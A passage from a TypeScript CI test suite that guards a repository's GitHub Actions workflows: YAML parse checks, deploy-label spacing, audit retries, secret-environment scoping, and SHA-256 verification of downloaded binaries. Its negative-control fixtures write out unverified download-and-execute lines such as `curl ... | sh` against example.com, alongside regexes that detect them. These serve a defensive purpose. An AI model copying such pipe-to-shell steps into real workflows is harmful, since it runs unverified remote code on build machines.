          `${file}:${b.line} "${b.text}" is indented under "${b.after}:", which already has a value`,
        )
      }
    }
    expect(
      problems,
      'This is invalid YAML. GitHub cannot parse the file, so it produces a run named\n' +
        'after the path with no jobs — and NOT a failed check on the pull request, so CI\n' +
        'goes green. Usually caused by deleting a parent key and leaving its children.\n' +
        `${problems.join('\n')}`,
    ).toEqual([])
  })

  /**
   * TWELFTH RULE — a monitor that watches a file nobody can parse is not a monitor.
   *
   * heartbeat.yml holds a WATCHED list of workflow files and alarms when one has not
   * succeeded inside its budget. On 2026-08-30 `diagnostics-digest.yml` became
   * unparseable and GitHub produced a run NAMED AFTER THE FILE PATH with zero jobs
   * and conclusion `failure`. Twelve green ticks sat on the same commit. The
   * eleventh rule above catches the YAML shape that caused it; this one catches the
   * class the WATCHED list is uniquely exposed to — a name in that list that no
   * longer resolves to a workflow with any jobs at all, whether because the file was
   * renamed, deleted, or broken.
   *
   * A watcher pointed at a filename is only as good as the filename, and nothing
   * else in this repository compares the two.
   */
  it('every workflow heartbeat.yml watches exists, parses, and declares a job', () => {
    // ⚠️ THE CHARACTER CLASS IS DELIBERATELY WIDE. It was `[a-z0-9-]` for about ten
    // minutes, and a control that renamed a watched file to `perf-watch-GONE.yml`
    // did NOT fail this rule — the uppercase name simply stopped matching, so the
    // entry dropped out of the list and the loop below had nothing to complain
    // about. A guard that quietly narrows its own input is the failure mode this
    // whole suite exists to prevent, so the count assertion below is not optional.
    const watched = [...read('heartbeat.yml').matchAll(/^\s*([A-Za-z0-9._-]+\.ya?ml):\d+:/gm)].map(
      (m) => m[1] as string,
    )

    expect(
      watched.length,
      'no WATCHED entries were parsed out of heartbeat.yml — if the list moved, move ' +
        'this matcher with it rather than letting the assertion pass on an empty set',
    ).toBeGreaterThan(0)

    const problems: string[] = []
    for (const file of watched) {
      if (!existsSync(join(WORKFLOW_DIR, file))) {
        problems.push(`${file} is watched by heartbeat.yml but does not exist`)
        continue
      }
      const source = read(file)
      if (orphanedKeys(source).length > 0) {
        problems.push(`${file} is watched but does not parse — GitHub will run zero jobs from it`)
      }
      if (declaredJobs(source).length === 0) {
        problems.push(`${file} is watched but declares no jobs`)
      }
    }

    expect(
      problems,
      'heartbeat.yml watches a workflow that cannot report anything. Its alarm would ' +
        'fire only after the staleness budget expired — eight days in the case that ' +
        'motivated this rule — and the run it is watching for would never appear.\n' +
        `${problems.join('\n')}`,
    ).toEqual([])
  })

  /**
   * THIRTEENTH RULE — a deploy label with a SPACE in it breaks the deploy.
   *
   * Added 2026-08-31 after it did exactly that, in run 33389281950. The CMS deploy
   * goes through `opennextjs-cloudflare`, whose `runWrangler` calls
   * `spawnSync(..., { shell: true })` — and Node itself warns that with that option
   * arguments are "not escaped, only concatenated". So the argv array is joined into
   * a shell string and a quoted value containing a space is re-split:
   *
   *   --message "c8f130b main"  ->  ["deploy","--message","c8f130b","main"]
   *   --message "c8f130b@main"  ->  ["deploy","--message","c8f130b@main"]
   *
   * `wrangler deploy` takes an optional `[script]` positional, so the stray `main`
   * became the entry point and the deploy died with `The entry-point file at "main"
   * was not found` — an error that names the git ref and says nothing about the ref.
   * Nothing was deployed; the gate held. But every gate had passed.
   */
  it('never gives DEPLOY_MESSAGE a value containing a space', async () => {
    const problems: string[] = []
    for (const file of await workflowFiles()) {
      for (const [i, line] of read(file).split('\n').entries()) {
        const raw = /^\s*DEPLOY_MESSAGE:\s*(.+?)\s*$/.exec(line)?.[1]
        // ⚠️ BLANK OUT `${{ … }}` FIRST. Those expressions contain spaces of their own
        // (`${{ github.sha }}`), and the first version of this rule flagged the very
        // line it was written to bless. What breaks the deploy is a space BETWEEN two
        // values, not the whitespace inside an expression GitHub evaluates before the
        // shell ever sees it.
        const value = raw?.replace(/\$\{\{[^}]*\}\}/g, 'X')
        if (value !== undefined && /\s/.test(value)) {
          problems.push(`${file}:${i + 1} DEPLOY_MESSAGE is \`${value}\` — it contains a space`)
        }
      }
    }
    expect(
      problems,
      'A deploy label with a space in it is re-split by the shell that opennextjs-\n' +
        'cloudflare uses to invoke wrangler, and the trailing word becomes wrangler\u2019s\n' +
        '`[script]` positional. Join the parts with `@` or `-`, never a space.\n' +
        `${problems.join('\n')}`,
    ).toEqual([])
  })

  it('the DEPLOY_MESSAGE rule can actually fail (negative control)', () => {
    const deployMessageValue = (line: string) =>
      /^\s*DEPLOY_MESSAGE:\s*(.+?)\s*$/.exec(line)?.[1]?.replace(/\$\{\{[^}]*\}\}/g, 'X')
    expect(/\s/.test(deployMessageValue('          DEPLOY_MESSAGE: abc123 main') ?? '')).toBe(true)
    expect(/\s/.test(deployMessageValue('          DEPLOY_MESSAGE: abc123@main') ?? '')).toBe(false)
    // The real shapes: an expression pair joined by `@` is FINE, separated by a space
    // is NOT — even though both contain spaces before the blanking step.
    //
    // Assembled from fragments because a literal `$`+`{{` in a TS string trips biome's
    // noTemplateCurlyInString, exactly as the parse-guard control above records.
    const EXPR_A = `$${'{{'} github.sha }}`
    const EXPR_B = `$${'{{'} github.ref_name }}`
    expect(
      /\s/.test(deployMessageValue(`          DEPLOY_MESSAGE: ${EXPR_A}@${EXPR_B}`) ?? ''),
    ).toBe(false)
    expect(
      /\s/.test(deployMessageValue(`          DEPLOY_MESSAGE: ${EXPR_A} ${EXPR_B}`) ?? ''),
    ).toBe(true)
    // And the matcher must not fire on an unrelated line, or every workflow fails.
    expect(deployMessageValue('          CLOUDFLARE_ACCOUNT_ID: abc')).toBeUndefined()
  })

  it('the watched-workflow rule can actually fail (negative control)', () => {
    // A watched name that does not resolve, and a watched file that parses to no jobs.
    expect(existsSync(join(WORKFLOW_DIR, 'no-such-workflow.yml'))).toBe(false)
    expect(declaredJobs('on:\n  push:\n')).toEqual([])
    // …and the real list must not be empty, or the loop above would assert nothing.
    const watched = [...read('heartbeat.yml').matchAll(/^\s*([A-Za-z0-9._-]+\.ya?ml):\d+:/gm)]
    expect(watched.length).toBeGreaterThanOrEqual(4)
  })

  it('the parse guard can actually fail (negative control)', () => {
    // The exact shape shipped in this PR: `env:` removed, GH_TOKEN left behind.
    const broken = [
      'jobs:',
      '  digest:',
      '    runs-on: ubuntu-latest',
      '    timeout-minutes: 10',
      // The VALUE is irrelevant to the rule and is written plainly here on purpose:
      // a literal `${{ … }}` in a TS string trips biome's noTemplateCurlyInString.
      "      GH_TOKEN: <the workflow's own token>",
      '    steps:',
      '      - run: echo hi',
    ].join('\n')
    expect(orphanedKeys(broken)).toHaveLength(1)
    expect(orphanedKeys(broken)[0]?.text).toContain('GH_TOKEN')

    // And legitimate nesting must NOT trip it, or the rule above is unusable.
    const fine = [
      'jobs:',
      '  build:',
      '    runs-on: ubuntu-latest',
      '    env:',
      '      TOKEN: abc',
      '    steps:',
      '      - name: x',
      '        run: |',
      '          deeper: this is shell, not yaml',
      '      - name: y',
      '        env:',
      '          A: b',
    ].join('\n')
    expect(orphanedKeys(fine)).toEqual([])
  })

  /**
   * THE AUDIT STEP'S RETRY MUST STAY SCOPED TO THE NETWORK ERROR.
   *
   * `audit-ci` exits 1 both when it finds a high/critical advisory and when it cannot
   * reach the registry — and `deploy` lists the audit job in `needs`. On 2026-09-04 a
   * degraded runner blocked the production deploy FIVE times while the same audit passed
   * locally on the same commit: `code ERR_SOCKET_TIMEOUT: undefined`, and decisively no
   * advisory list, because audit-ci prints one when it finds something.
   *
   * So the step retries, but only on that signature; a finding still fails on the first
   * attempt. What this pins is a well-meant simplification: dropping the guard, or
   * reaching for `--pass-enoaudit`, would turn "the registry was unreachable" into a PASS
   * and let a real advisory ship on a flaky day. audit-ci's own `retry-count` cannot be
   * used instead — it is keyed on message matching and upstream ships
   * `pnpm: []  // TODO: Identify retry-able error message for pnpm`.
   *
   * Read off the source string like every other guard here, for the reason in this file's
   * header: no YAML dependency to prune out from under it.
   */
  /**
   * The `run:` block that invokes audit-ci, with comment lines stripped.
   *
   * Both halves matter. Isolating the BLOCK stops an assertion matching shell from an
   * unrelated step; stripping COMMENTS stops it matching the step's own prose — the first
   * draft of this test failed because the block's comment mentions `--pass-enoaudit` while
   * explaining why that flag is inert, which is exactly the string the check forbids.
   */
  function auditSteps(source: string): string[] {
    const blocks: string[][] = []
    for (const { line } of shellLines(source)) {
      if (/^\s*(?:- )?run:/.test(line)) blocks.push([])
      blocks.at(-1)?.push(line)
    }
    return blocks
      .map((block) => block.filter((line) => !/^\s*#/.test(line)).join('\n'))
      .filter((block) => block.includes('audit-ci'))
  }

  it('retries the vulnerability audit only on the network signature, never on a finding', async () => {
    const found: { name: string; shell: string }[] = []
    for (const name of await workflowFiles()) {
      for (const shell of auditSteps(read(name))) found.push({ name, shell })
    }

    // The guard must not pass by finding nothing.
    expect(found.length).toBeGreaterThan(0)

    for (const { name, shell } of found) {
      expect(shell, `${name}: the audit step must retry`).toMatch(/for\s+\w+\s+in/)
      expect(shell, `${name}: the retry must be gated on ERR_SOCKET_TIMEOUT`).toContain(
        'ERR_SOCKET_TIMEOUT',
      )
      expect(shell, `${name}: a finding must not be retried`).toMatch(/not retrying/i)
      expect(
        shell,
        `${name}: --pass-enoaudit would turn an unreachable registry into a pass`,
      ).not.toContain('--pass-enoaudit')
    }
  })

  /**
   * The retry budget must fit the job that runs it.
   *
   * ⚠️ THIS EXISTS BECAUSE THE RETRY SHIPPED WITH THE WRONG ARITHMETIC. At 3 attempts the
   * audit job died at its own 20-minute ceiling mid-attempt-3 on the very next run, and a
   * budget death reports as `cancelled` — indistinguishable at a glance from a second push
   * having killed the run, which CLAUDE.md warns about for exactly this reason. The two
   * measurements needed were already sitting in the workflow comment; only the multiplication
   * was missing. So the numbers are pinned here where they cannot drift apart silently.
   *
   * Measured 2026-09-04 on run 33859265482: `pnpm/action-setup` 426 s, checkout + setup-node
   * + install 31 s, and a failing `audit-ci` attempt 251 s then 266 s.
   */
  const FIXED_JOB_OVERHEAD_SECONDS = 460
  const FAILING_ATTEMPT_SECONDS = 270
  const SLEEP_BETWEEN_ATTEMPTS_SECONDS = 15

  function worstCaseSeconds(attempts: number): number {
    return (
      FIXED_JOB_OVERHEAD_SECONDS +
      attempts * FAILING_ATTEMPT_SECONDS +
      (attempts - 1) * SLEEP_BETWEEN_ATTEMPTS_SECONDS
    )
  }

  it('every audit retry budget fits inside its own job timeout', async () => {
    const checked: string[] = []
    for (const name of await workflowFiles()) {
      const source = read(name)
      for (const shell of auditSteps(source)) {
        const attempts = Number(/attempts=(\d+)/.exec(shell)?.[1])
        expect(attempts, `${name}: the audit step must declare an attempt count`).toBeGreaterThan(0)

        // The `timeout-minutes` of the job this step belongs to: the nearest one ABOVE the
        // step, so a job reordering cannot quietly re-point it.
        //
        // ⚠️ ANCHOR ON `attempts=N`, NOT ON THE STEP'S FIRST LINE. The first draft of this
        // test anchored on `shell.split('\n')[0]`, which is the literal `run: |` — a line
        // that appears in every job. `indexOf` therefore found the FIRST one in the file and
        // read an unrelated job's 30-minute ceiling, so `attempts=3` inside a 20-minute job
        // sailed through. The negative control below is what caught it: written to fail, it
        // passed. `attempts=` occurs exactly once per workflow, which is why it is the anchor.
        const anchor = source.indexOf(`attempts=${attempts}`)
        expect(anchor, `${name}: could not locate the attempts= line`).toBeGreaterThan(0)
        const upToStep = source.slice(0, anchor)
        const timeout = Number([...upToStep.matchAll(/timeout-minutes:\s*(\d+)/g)].at(-1)?.[1])
        expect(timeout, `${name}: the audit job must set timeout-minutes`).toBeGreaterThan(0)

        const worst = worstCaseSeconds(attempts)
        expect(
          worst,
          `${name}: ${attempts} attempts need ${(worst / 60).toFixed(1)} min worst case but the job allows ${timeout} min — the job will be CANCELLED mid-attempt, which reads as a cancelled run rather than a failure`,
        ).toBeLessThanOrEqual(timeout * 60)
        checked.push(`${name}:${attempts}/${timeout}m`)
      }
    }
    // Must not pass by finding nothing to check.
    expect(checked.length).toBeGreaterThan(0)
  })

  it('the budget check fails at the count that actually died (negative control)', () => {
    // 3 attempts inside 20 minutes is precisely what was cancelled on 2026-09-04.
    expect(worstCaseSeconds(3)).toBeGreaterThan(20 * 60)
    expect(worstCaseSeconds(2)).toBeLessThanOrEqual(20 * 60)
  })

  it('the audit-retry check can actually fail (negative control)', () => {
    // The step as it stood until 2026-09-04: one command, no loop, no signature guard.
    const bare = [
      'jobs:',
      '  audit:',
      '    steps:',
      '      - run: pnpm exec audit-ci --config audit-ci.jsonc',
    ].join('\n')
    const shell = auditSteps(bare)
    expect(shell).toHaveLength(1)
    expect(shell[0]).not.toMatch(/for\s+\w+\s+in/)
    expect(shell[0]).not.toContain('ERR_SOCKET_TIMEOUT')
    expect(shell[0]).not.toMatch(/not retrying/i)

    // And a step reaching for the inert flag must be caught.
    const withEnoaudit = bare.replace('audit-ci.jsonc', 'audit-ci.jsonc --pass-enoaudit')
    expect(auditSteps(withEnoaudit)[0]).toContain('--pass-enoaudit')
  })

  /**
   * SIXTEENTH RULE, added 2026-09-24 — a job that reads a secret must declare the
   * environment the secret lives in.
   *
   * Every Actions secret in this repository lives ONLY in the `production` environment:
   * `gh secret list` at repository level is empty, and `gh secret list --env production`
   * holds all six. A job that references one without declaring `environment: production`
   * is not refused. `${{ secrets.X }}` simply evaluates to an EMPTY STRING, and the job
   * goes green. A weekly R2 budget robot drafted on 2026-09-24 had exactly this bug before
   * it merged: every run would have called Cloudflare with no token, and the only symptom
   * would have been a robot that never reported anything.
   *
   * ⚠️ ci.yml's deploy job calls its environment "a LABEL" that "still earns" only the
   * deployment URL. Since the secrets moved into it, that is no longer the whole story:
   * delete that block and every wrangler step in the deploy runs with no token. This rule
   * is what stops the deletion going green.
   *
   * Scope: the job's own `env:`, and every step's `env:` and `with:`, which are the places
   * a secret is read here (a secret inside `run:` is already refused above). A job-level
   * `secrets:` passed to a reusable workflow is deliberately out of scope: `environment`
   * cannot be declared on such a caller, only in the called workflow's own jobs.
   * `secrets.GITHUB_TOKEN` is exempt, because GitHub mints it per job in no environment.
   * Only a real `${{ … }}` expression counts; a workflow may name a secret in a YAML
   * comment (deploy-shrink.yml did), and prose is not a read.
   */
  type SecretRead = { job: string; line: number; secret: string; production: boolean }

  function secretReads(source: string): SecretRead[] {
    const lines = source.split('\n')
    const jobsAt = lines.findIndex((l) => /^jobs:\s*$/.test(l))
    if (jobsAt === -1) return []

    const all: SecretRead[] = []
    let job: string | null = null
    let reads: { line: number; secret: string }[] = []
    let production = false
    // Mapping keys that are open above the current line, innermost last.
    let open: { indent: number; key: string }[] = []
    // Inside a `|` / `>` block scalar: the key's indent, and whether it sits under env:/with:.
    let block: { indent: number; inScope: boolean } | null = null

    const close = () => {
      if (job === null) return
      for (const r of reads) all.push({ job, ...r, production })
    }
    const collect = (text: string, line: number) => {
      for (const expr of text.matchAll(/\$\{\{([\s\S]*?)\}\}/g)) {
        for (const ref of (expr[1] ?? '').matchAll(
          /\bsecrets\s*(?:\.\s*(\w+)|\[\s*['"]([^'"]+)['"]\s*\])/g,
        )) {
          const secret = ref[1] ?? ref[2] ?? ''
          if (secret !== 'GITHUB_TOKEN') reads.push({ line, secret })
        }
      }
    }
    const inSecretScope = () => open.some((o) => o.key === 'env' || o.key === 'with')

    for (let i = jobsAt + 1; i < lines.length; i++) {
      const line = lines[i] ?? ''
      // A non-indented line ends the jobs block entirely.
      if (line.trim() !== '' && !/^\s/.test(line)) break
      const header = /^ {2}([A-Za-z_][\w-]*):\s*$/.exec(line)
      if (header) {
        close()
        job = header[1] ?? null
        reads = []
        production = false
        open = []
        block = null
        continue
      }
      if (job === null || line.trim() === '') continue

      const indent = line.search(/\S/)
      if (block) {
        // A block scalar under `with:` (github-script's `script: |`) is still an input.
        if (indent > block.indent) {
          if (block.inScope) collect(line, i + 1)
          continue
        }
        block = null
      }
      if (line.trimStart().startsWith('#')) continue

      // `- key: value` opens a list item whose keys sit two columns right of the dash.
      const m = /^(\s*)(-\s+)?([\w.-]+):(?:\s+(.*?))?\s*$/.exec(line)
      if (!m) {
        if (inSecretScope()) collect(line, i + 1)
        continue
      }
      const keyIndent = indent + (m[2]?.length ?? 0)
      while ((open.at(-1)?.indent ?? -1) >= keyIndent) open.pop()
      const key = m[3] ?? ''
      const value = (m[4] ?? '').replace(/\s+#.*$/, '')

      // Only a JOB-LEVEL `environment:` counts: an action input of the same name, under
      // a step's `with:`, declares nothing.
      if (open.length === 0 && key === 'environment') {
        if (/^['"]?production['"]?$/.test(value)) production = true
        if (/^\{.*\bname\s*:\s*['"]?production['"]?\s*[,}]/.test(value)) production = true
      }
      const parent = open.at(-1)
      if (
        open.length === 1 &&
        parent?.key === 'environment' &&
        key === 'name' &&
        /^['"]?production['"]?$/.test(value)
      ) {
        production = true
      }

      const inScope = inSecretScope() || key === 'env' || key === 'with'
      if (inScope) collect(line, i + 1)
      if (/^[|>]/.test(value)) block = { indent: keyIndent, inScope }
      else if (value === '') open.push({ indent: keyIndent, key })
    }
    close()
    return all
  }

  it('declares environment: production on every job that reads a secret', async () => {
    const offenders: string[] = []
    let seen = 0

    for (const file of await workflowFiles()) {
      for (const r of secretReads(read(file))) {
        seen++
        if (!r.production) {
          offenders.push(
            `${file}:${r.line} job "${r.job}" reads secrets.${r.secret} but does not declare environment: production`,
          )
        }
      }
    }

    // The guard must not pass by finding nothing: four workflows read secrets today.
    expect(seen, 'no secret read was parsed out of any workflow').toBeGreaterThan(0)
    expect(
      offenders,
      'Every secret in this repository lives ONLY in the `production` environment. A job\n' +
        'that reads one without declaring `environment: production` gets an EMPTY string,\n' +
        'and CI stays green. Add `environment: production` to the job.\n' +
        `${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('the environment rule can actually fail (negative control)', () => {
    const offendersOf = (source: string) =>
      secretReads(source)
        .filter((r) => !r.production)
        .map(({ job, line, secret }) => ({ job, line, secret }))

    // The shape the R2 budget robot had: secrets read through step env: and with:, no
    // environment. `lint` reads nothing, and GITHUB_TOKEN is exempt, so only the two
    // production secrets are reported — proving the parser distinguishes rather than
    // returning [] (or everything) for every input.
    const missing = `
jobs:
  budget:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      # A comment naming secrets.PAYLOAD_SECRET is prose, not a read.
      - name: query
        env:
          CLOUDFLARE_API_TOKEN: \${{ secrets.CLOUDFLARE_API_TOKEN }}
          GH_TOKEN: \${{ secrets.GITHUB_TOKEN }}
        run: echo hi
      - uses: example/action@0000000000000000000000000000000000000000 # v1.0.0
        with:
          environment: production
          token: \${{ secrets.SENTRY_AUTH_TOKEN }}
  lint:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - run: echo hi
`
    // The step input named `environment` above must NOT satisfy the rule.
    expect(offendersOf(missing)).toEqual([
      { job: 'budget', line: 10, secret: 'CLOUDFLARE_API_TOKEN' },
      { job: 'budget', line: 16, secret: 'SENTRY_AUTH_TOKEN' },
    ])

    const declare = (form: string) =>
      missing.replace(
        '    timeout-minutes: 5\n    steps:\n      # A',
        `    timeout-minutes: 5\n${form}    steps:\n      # A`,
      )

    // All three legal spellings must pass, or the rule would be unfollowable.
    for (const form of [
      '    environment: production\n',
      '    environment:\n      name: production\n      url: https://example.com\n',
      '    environment: { name: production }\n',
    ]) {
      const fixed = declare(form)
      expect(fixed, 'the replacement must actually have changed the source').not.toBe(missing)
      expect(offendersOf(fixed), form).toEqual([])
    }

    // A different environment holds none of the secrets, so it is still a failure.
    expect(offendersOf(declare('    environment: staging\n'))).toHaveLength(2)

    // A job-level env: read is in scope too, not only a step's.
    const jobEnv = [
      'jobs:',
      '  digest:',
      '    runs-on: ubuntu-latest',
      '    env:',
      '      TOKEN: <read below>',
      '    steps:',
      '      - run: echo hi',
    ]
      .join('\n')
      .replace('<read below>', `$${'{{'} secrets.CLOUDFLARE_API_TOKEN }}`)
    expect(offendersOf(jobEnv)).toEqual([
      { job: 'digest', line: 5, secret: 'CLOUDFLARE_API_TOKEN' },
    ])
  })

  /**
   * NINETEENTH RULE — every workflow step that downloads a binary (`curl -o`/`--output`/
   * `-O`/`--remote-name`, shell redirects to a file other than `/dev/null`, piped
   * `curl | tar`/`sh`, or `wget`) and extracts or executes it must verify a pinned
   * 64-hex SHA-256 digest with `sha256sum -c`/`--check` before extraction or execution.
   *
   * Added after `actionlint` in ci.yml's `verify-tests` job (which runs with
   * `cache-mode: write`) downloaded and extracted its release tarball with no checksum
   * check, while all seven other workflow binary downloads already verified pinned
   * SHA-256 digests. Parsed via YAML AST so the negative control can run it on
   * synthetic steps.
   */
  type BinaryDownloadCheck = {
    job: string
    name: string
    line: number
    reasons: string[]
  }

  function isBinaryDownloadCommand(cmd: string): boolean {
    if (/\bcurl\b/.test(cmd)) {
      // Explicit output file: `-o <path>`, `--output <path>`, `--output=<path>`, or combined short flags ending in `o` (e.g. `-fsSLo <path>`).
      const outMatch =
        /(?:^|\s)(?:-[A-Za-z]*o|--output)(?:\s+|=)(['"]?)(\S+?)\1(?:\s|$)/.exec(cmd) ??
        /(?:^|\s)-o(['"]?)(\S+?)\1(?:\s|$)/.exec(cmd)
      if (outMatch) {
        return (outMatch[2] ?? '') !== '/dev/null'
      }
      // Remote-name download: `-O`, `--remote-name`, or combined short flags containing `O` (e.g. `-fsSLO`).
      if (/(?:^|\s)(?:-[A-Za-z]*O\b|--remote-name\b)/.test(cmd)) {
        return true
      }
      // Stdout shell redirect to a file other than `/dev/null` (ignoring `2>/dev/null`, `2>&1`, `> /dev/null`).
      for (const redir of cmd.matchAll(/(?:^|[^0-9>&])1?>>?\s*(['"]?)(\S+?)\1(?:\s|[;&|]|$)/g)) {
        const target = redir[2] ?? ''
        if (target !== '' && !target.startsWith('&') && target !== '/dev/null') {
          return true
        }
      }
      // Piped download (e.g. `curl ... | tar`, `curl ... | sh`, `curl ... | bash`, `curl ... | sudo sh`).
      if (
        /(?<!\|)\|(?!\|)\s*(?:sudo\s+)?(?:tar|unzip|sh|bash|zsh|dash|gzip|gunzip|zcat|xz|bzip2|python\d*|node|tee)\b/.test(
          cmd,
        )
      ) {
        return true
      }
      return false
    }

    if (/\bwget\b/.test(cmd)) {
      if (/(?:^|\s)--spider\b/.test(cmd)) return false
      const outMatch =
        /(?:^|\s)(?:-[A-Za-z]*O|--output-document)(?:\s+|=)(['"]?)(\S+?)\1(?:\s|$)/.exec(cmd) ??
        /(?:^|\s)-O(['"]?)(\S+?)\1(?:\s|$)/.exec(cmd)
      if (outMatch) {
        const target = outMatch[2] ?? ''
        if (target === '/dev/null') return false
        if (target === '-') {
          // `wget -qO- url > /dev/null` is a probe, not a binary download.
          const hasNonNullRedir = [
            ...cmd.matchAll(/(?:^|[^0-9>&])1?>>?\s*(['"]?)(\S+?)\1(?:\s|[;&|]|$)/g),
          ].some(
            (m) =>
              (m[2] ?? '') !== '' && !(m[2] ?? '').startsWith('&') && (m[2] ?? '') !== '/dev/null',
          )
          const hasPipe = /(?<!\|)\|(?!\|)/.test(cmd)
          return hasNonNullRedir || hasPipe
        }
      }
      return true
    }

    return false
  }

  function binaryDownloadChecks(source: string): BinaryDownloadCheck[] {
    const results: BinaryDownloadCheck[] = []

    for (const { job, stepNode, stepLine } of iterWorkflowSteps(source)) {
      const runNode = stepNode.get('run', true)
      if (!isScalar(runNode) || typeof runNode.value !== 'string') continue

      const nameVal = stepNode.get('name')
      const name =
        typeof nameVal === 'string' && nameVal.trim() !== ''
          ? nameVal.trim()
          : `step at line ${stepLine}`

      // Join backslash-continued lines into logical commands, skipping shell comments.
      const commands: string[] = []
      let pending = ''
      for (const raw of runNode.value.split('\n')) {
        const trimmed = raw.trim()
        if (trimmed === '' || trimmed.startsWith('#')) continue
        if (trimmed.endsWith('\\')) {
          pending += `${trimmed.slice(0, -1).trimEnd()} `
        } else {
          commands.push(`${pending}${trimmed}`)
          pending = ''
        }
      }
      if (pending !== '') commands.push(pending.trim())

      const downloadIndex = commands.findIndex((cmd) => isBinaryDownloadCommand(cmd))
      if (downloadIndex === -1) continue

      // Only binary/script download steps: must extract or execute at or after the download.
      // Match command position (start of line or after a shell operator) so `.tar.gz`
      // inside the URL or output path does not look like a `tar` invocation.
      const extractCmd = /(?:^|[;&|]\s*)(?:sudo\s+)?(?:tar|unzip|chmod\s+\+x|sh|bash)(?:\s|$)/
      const extractIndex = commands.findIndex(
        (cmd, idx) => idx >= downloadIndex && extractCmd.test(cmd),
      )
      if (extractIndex === -1) continue

      const reasons: string[] = []

      // Non-comment, URL-stripped step text must carry a pinned 64-hex SHA-256 digest.
      const stepSource = stepNode.range
        ? source.slice(stepNode.range[0], stepNode.range[1])
        : runNode.value
      const nonCommentText = stepSource
        .split('\n')
        .filter((l) => !l.trim().startsWith('#'))
        .join('\n')
        .replace(/https?:\/\/\S+/g, '')
      if (!/(?<![0-9a-fA-F])[0-9a-f]{64}(?![0-9a-fA-F])/.test(nonCommentText)) {
        reasons.push('missing pinned 64-hex SHA-256 digest')
      }

      const checkIndex = commands.findIndex((cmd) =>
        /\bsha256sum\s+(?:.*\s)?(?:-c|--check)\b/.test(cmd),
      )
      if (checkIndex === -1) {
        reasons.push('missing sha256sum -c / --check verification')
      } else if (checkIndex <= downloadIndex) {
        reasons.push('sha256sum runs before download completes')
      } else if (checkIndex >= extractIndex) {
        reasons.push('sha256sum runs after extraction or chmod +x')
      }

      results.push({ job, name, line: stepLine, reasons })
    }

    return results
  }

  it('verifies a pinned SHA-256 digest before extracting or executing every downloaded binary', async () => {
    const offenders: string[] = []
    let checked = 0

    for (const file of await workflowFiles()) {
      for (const entry of binaryDownloadChecks(read(file))) {
        checked++
        if (entry.reasons.length > 0) {
          offenders.push(
            `${file}:${entry.line} (${entry.job} / ${entry.name}): ${entry.reasons.join('; ')}`,
          )
        }
      }
    }

    expect(
      checked,
      'expected at least eight workflow binary download steps — guard must not pass on empty input',
    ).toBeGreaterThanOrEqual(8)

    expect(
      offenders,
      'Every workflow binary download (curl/wget) must verify a pinned 64-hex SHA-256\n' +
        'digest with sha256sum -c / --check before extraction or execution.\n' +
        `${offenders.join('\n')}`,
    ).toEqual([])
  })

  it('negative control: the binary-download checksum guard catches curl | tar, curl | sh, curl -O, redirects, wget, and missing/late/short verification while ignoring /dev/null probes', () => {
    const VALID_SHA = '8aca8db96f1b94770f1b0d72b6dddcb1ebb8123cb3712530b08cc387b349a3d8'
    const SHA_VAR = `$${'{'}TOOL_SHA256_X64}`
    const synthetic = [
      'jobs:',
      '  check:',
      '    runs-on: ubuntu-26.04',
      '    steps:',
      '      - name: http probe -o /dev/null',
      '        run: |',
      '          curl -s -o /dev/null -w "%{http_code}" https://example.com/health',
      '          tar --version',
      '      - name: http probe redirect /dev/null',
      '        run: |',
      '          curl -sf http://127.0.0.1:4173/ > /dev/null && exit 0',
      '          chmod +x /tmp/local-script.sh',
      '      - name: verified with env sha and -c',
      '        env:',
      `          TOOL_SHA256_X64: ${VALID_SHA}`,
      '        run: |',
      '          curl -sSfL \\',
      '            -o /tmp/tool.tar.gz \\',
      '            https://example.com/tool.tar.gz',
      `          echo "${SHA_VAR}  /tmp/tool.tar.gz" | sha256sum -c -`,
      '          tar -xzf /tmp/tool.tar.gz -C /tmp tool',
      '      - name: verified with inline sha and --check --strict',
      '        run: |',
      '          curl -fsSL -o /tmp/bin https://example.com/bin',
      `          echo "${VALID_SHA}  /tmp/bin" | sha256sum --check --strict -`,
      '          chmod +x /tmp/bin',
      '      - name: missing sha256sum',
      '        env:',
      `          TOOL_SHA256_X64: ${VALID_SHA}`,
      '        run: |',
      '          curl -sSfL -o /tmp/tool.tar.gz https://example.com/tool.tar.gz',
      '          tar -xzf /tmp/tool.tar.gz -C /tmp tool',
      '      - name: sha256sum after extraction',
      '        env:',
      `          TOOL_SHA256_X64: ${VALID_SHA}`,
      '        run: |',
      '          curl -sSfL -o /tmp/tool.tar.gz https://example.com/tool.tar.gz',
      '          tar -xzf /tmp/tool.tar.gz -C /tmp tool',
      `          echo "${SHA_VAR}  /tmp/tool.tar.gz" | sha256sum -c -`,
      '      - name: short digest',
      '        env:',
      '          TOOL_SHA256_X64: 8aca8db96f1b9477',
      '        run: |',
      '          curl -sSfL -o /tmp/tool.tar.gz https://example.com/tool.tar.gz',
      `          echo "${SHA_VAR}  /tmp/tool.tar.gz" | sha256sum -c -`,
      '          tar -xzf /tmp/tool.tar.gz -C /tmp tool',
      '      - name: piped curl to tar',
      '        run: |',
      '          curl -fsSL https://example.com/tool.tar.gz | tar -xz -C /tmp',
      '      - name: piped curl to sh',
      '        run: |',
      '          curl -fsSL https://example.com/install.sh | sh',
      '      - name: curl -O without verification',
      '        run: |',
      '          curl -fsSLO https://example.com/tool.tar.gz',
      '          tar -xzf tool.tar.gz -C /tmp',
      '      - name: curl redirect to file without verification',
      '        run: |',
      '          curl -fsSL https://example.com/tool > /tmp/tool',
      '          chmod +x /tmp/tool',
      '      - name: wget without verification',
      '        run: |',
      '          wget -q https://example.com/tool.tar.gz',
      '          tar -xzf tool.tar.gz -C /tmp',
    ].join('\n')

    const checks = binaryDownloadChecks(synthetic)
    expect(checks.map((c) => c.name)).toEqual([
      'verified with env sha and -c',
      'verified with inline sha and --check --strict',
      'missing sha256sum',
      'sha256sum after extraction',
      'short digest',
      'piped curl to tar',
      'piped curl to sh',
      'curl -O without verification',
      'curl redirect to file without verification',
      'wget without verification',
    ])
    expect(checks[0]?.reasons).toEqual([])
    expect(checks[1]?.reasons).toEqual([])
    expect(checks[2]?.reasons).toEqual(['missing sha256sum -c / --check verification'])
    expect(checks[3]?.reasons).toEqual(['sha256sum runs after extraction or chmod +x'])
    expect(checks[4]?.reasons).toEqual(['missing pinned 64-hex SHA-256 digest'])
    expect(checks[5]?.reasons).toEqual([
      'missing pinned 64-hex SHA-256 digest',
      'missing sha256sum -c / --check verification',
    ])
    expect(checks[6]?.reasons).toEqual([
